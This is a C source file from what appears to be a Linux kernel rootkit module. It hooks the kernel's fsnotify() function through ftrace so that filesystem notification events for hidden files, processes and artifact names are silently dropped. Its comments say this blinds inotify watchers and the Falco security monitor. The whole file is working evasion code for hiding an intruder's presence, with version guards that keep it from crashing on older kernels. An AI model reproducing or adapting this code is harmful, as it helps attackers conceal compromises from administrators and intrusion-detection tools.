#include <linux/version.h>
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,9,0)
/* fsnotify 5th arg is const struct qstr *file_name only since 5.9.
 * On older kernels (5.4, 4.4, 3.10) it was const unsigned char * or
 * the parameter didn't exist — hooking with the wrong signature panics.
 * Guard the entire file; the header provides inline stubs for <5.9. */

#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/hiding_directory_def.h"
#include "../include/nch_str.h"
#include "../include/hidden_pids.h"
#include "../include/hiding_stat.h"

/*
 * fsnotify hook — suppress inotify/fanotify events for hidden files.
 *
 * fsnotify() is the single dispatch point for ALL filesystem notification
 * events (inotify, fanotify, dnotify).  Hooking it once covers all watchers
 * including Falco (fanotify FAN_OPEN_EXEC_PERM) and inotifywait (inotify).
 *
 * fsnotify is NOT a syscall — it uses normal C calling convention.
 * The hook must match the original signature exactly (not pt_regs).
 *
 * Signature (stable from kernel 5.9 through 6.12+):
 *   int fsnotify(__u32 mask, const void *data, int data_type,
 *                struct inode *dir, const struct qstr *file_name,
 *                struct inode *inode, u32 cookie);
 */

/* data_type constants from include/linux/fsnotify_backend.h (stable 5.9+).
 * Defined locally to avoid pulling in the full fsnotify backend header. */
#define NCH_FSNOTIFY_EVENT_PATH   1
#define NCH_FSNOTIFY_EVENT_INODE  2

static int (*orig_fsnotify)(__u32, const void *, int,
                            struct inode *, const struct qstr *,
                            struct inode *, u32);


/*
 * Check a kernel-space dentry/file name against suppression criteria.
 * Returns true if the notification event should be silently dropped.
 */
static notrace bool notify_name_hidden(const char *name)
{
    int i, pid;
    bool unlocked;

    if (!name)
        return false;

    /* fsnotify events can run while the caller holds filesystem locks, so
     * only the CACHED unlock state is safe here — nch_should_hide_name()
     * would call nch_unlock_probe() (filp_open/kernel_read) per event and
     * deadlocked early boot (lvm2/tmpfiles waiting on inotify). */
    unlocked = nch_unlock_cached_state();
    if (nch_is_artifact_name(name))
        return !unlocked;
    if (nch_is_zz_netcore(name))
        return !nch_zz_netcore_visible() && !unlocked;

    if (!unlocked) {
        for (i = 0; nch_patterns[i]; i++) {
            if (ci_contains(name, nch_patterns[i]))
                return true;
        }
    }

    if (kstrtoint(name, 10, &pid) < 0)
        return false;

    return is_hidden_pid(pid) || is_child_pid(pid) || pid_is_thread(pid);
}
static notrace int hook_fsnotify(__u32 mask, const void *data, int data_type,
                                 struct inode *dir,
                                 const struct qstr *file_name,
                                 struct inode *inode, u32 cookie)
{
    /* Fast path: most child-event notifications carry file_name. */
    if (file_name && notify_name_hidden(file_name->name))
        return 0;

    /* Fallback: when a direct inode watch fires (e.g. inotifywait on the
     * file itself), file_name is NULL but data carries the dentry/path. */
    if (!file_name && data) {
        const char *dname = NULL;

        if (data_type == NCH_FSNOTIFY_EVENT_PATH) {
            const struct path *p = data;
            if (p->dentry)
                dname = p->dentry->d_name.name;
        }
        /* FSNOTIFY_EVENT_INODE: struct inode*, no name available. */

        if (dname && notify_name_hidden(dname))
            return 0;
    }

    return orig_fsnotify(mask, data, data_type, dir, file_name,
                         inode, cookie);
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("fsnotify", hook_fsnotify, &orig_fsnotify),
};
#else
/* <4.17: bodies are ftrace-style — registered but inert would crash
 * (NULL RIP, serial-verified). Gated empty until per-hook conversion
 * (P6). See docs/KPROBE_BACKEND.md. */
static struct ftrace_hook hooks[0];
#endif

notrace int hiding_notify_init(void)
{
    /* Best-effort: fsnotify is internal and may be absent when
     * CONFIG_FSNOTIFY=n.  Never fail module load for this. */
    fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
    return 0;
}

notrace void hiding_notify_exit(void)
{
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}

#endif /* KERNEL_VERSION(5,9,0) */
